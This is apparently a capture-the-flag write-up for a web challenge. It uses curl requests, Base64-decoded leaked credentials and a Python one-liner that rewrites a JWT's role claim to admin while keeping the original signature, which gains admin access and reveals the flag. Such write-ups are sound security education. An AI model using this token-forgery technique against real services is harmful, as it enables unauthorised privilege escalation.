## Challenge Title: BLANK SIGNATURE 

### Flag: HQ11{8051e66c0f6f65059b2361079e2ff21e}


1. I started by checking the website: 
2. export TARGET="http://challenge.tcshackquest.com:14559" 
3. curl -i "$TARGET/" 
4. I found a login form that sends username and password to /auth. 
5. Found credentials 
6. I submitted dummy credentials:curl -i -X POST "$TARGET/auth" -d "username=test&password=test" -c cookies.txt 
8. The failed-login page contained Base64-encoded credentials. I decoded them: 
9. echo Y3liZXJwdW5r | base64 -d 
10. echo ZWRnZXJ1bm5lcnM= | base64 -d 
11. Credentials found: 
12. Username: cyberpunk 
13. Password: edgerunners 
14. Login and inspect dashboard 
15. curl -i -X POST "$TARGET/auth" -d "username=cyberpunk&password=edgerunners" -c cookies.txt 
16. Login was successful and returned a JWT in the token cookie. 
17. I accessed the private dashboard: 
18. curl -i "$TARGET/private" -b cookies.txt 
19. The dashboard showed a normal user account and hinted at inspecting the authentication token. 
20. Inspect and modify JWT 
21. The JWT used HS256 and contained: 
22.  { "username": "cyberpunk","role": "user"} 
23. I logged in again to obtain a fresh token: 
24. curl -s -i -X POST "$TARGET/auth" -d "username=cyberpunk&password=edgerunners" -c cookies.txt 
25. Then I modified the JWT payload, changing role from user to admin, while keeping the original signature unchanged. 
26. python3 -c 'import json,base64; t=open("cookies.txt").read().split("token\t")[1].strip(); h,p,s=t.split("."); d=json.loads(base64.urlsafe_b64decode(p+"="*(len(p)%4))); d["role"]="admin"; print(h+"."+base64.urlsafe_b64encode(json.dumps(d,separators=(",",":")).encode()).decode().rstrip("=")+"."+s)' 
27. I sent the modified JWT to /private: 
28. MODIFIED_TOKEN='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImN5YmVycHVuayIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc5NjQ2Mjg5MSwiZXhwIjoxNzk2NDYyOTUxfQ.dqZAapJEq4KZjRj8oppzj3r2tebkeJ6GWHQvrO5zVBU' 
29. curl -i "$TARGET/private" -H "Cookie: token=$MODIFIED_TOKEN" 
30. The server accepted the modified token and displayed the Admin Dashboard. 
31. Final Flag : HQ11{8051e66c0f6f65059b2361079e2ff21e} 
